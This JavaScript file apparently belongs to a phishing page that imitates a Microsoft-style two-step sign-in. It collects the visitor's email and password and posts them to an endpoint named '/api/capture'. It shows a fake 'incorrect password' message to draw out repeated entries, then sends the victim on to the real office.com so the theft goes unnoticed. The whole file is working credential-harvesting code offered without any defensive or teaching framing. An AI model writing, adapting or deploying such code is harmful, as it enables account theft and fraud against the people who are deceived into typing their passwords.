const $ = (id) => document.getElementById(id);
let email = '';

function showPasswordStep() {
  email = $('email').value.trim();
  $('shown').textContent = email;
  $('step1').hidden = true;
  $('step2').hidden = false;
  $('title').textContent = 'Enter password';
  $('err').hidden = true;
  $('password').focus();
}

$('step1').addEventListener('submit', (event) => {
  event.preventDefault();
  showPasswordStep();
});

$('back').addEventListener('click', (event) => {
  event.preventDefault();
  $('step2').hidden = true;
  $('step1').hidden = false;
  $('title').textContent = 'Sign in';
  $('err').hidden = true;
  $('email').focus();
});

$('password').addEventListener('input', () => { $('err').hidden = true; });

$('step2').addEventListener('submit', async (event) => {
  event.preventDefault();
  const button = event.target.querySelector('button');
  const password = $('password').value;
  button.disabled = true;
  button.textContent = 'Signing in...';

  try {
    const response = await fetch('/api/capture', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ email, password })
    });
    const data = await response.json();
    if (data.ok === false) {
      $('err').textContent = 'That password is incorrect. Try again.';
      $('err').hidden = false;
      $('password').value = '';
      $('password').focus();
      return;
    }
    window.location.assign(data.redirect || 'https://www.office.com');
  } catch (_) {
    $('err').textContent = 'We couldn’t sign you in. Check your connection and try again.';
    $('err').hidden = false;
    $('password').value = '';
    $('password').focus();
  } finally {
    button.disabled = false;
    button.textContent = 'Sign in';
  }
});
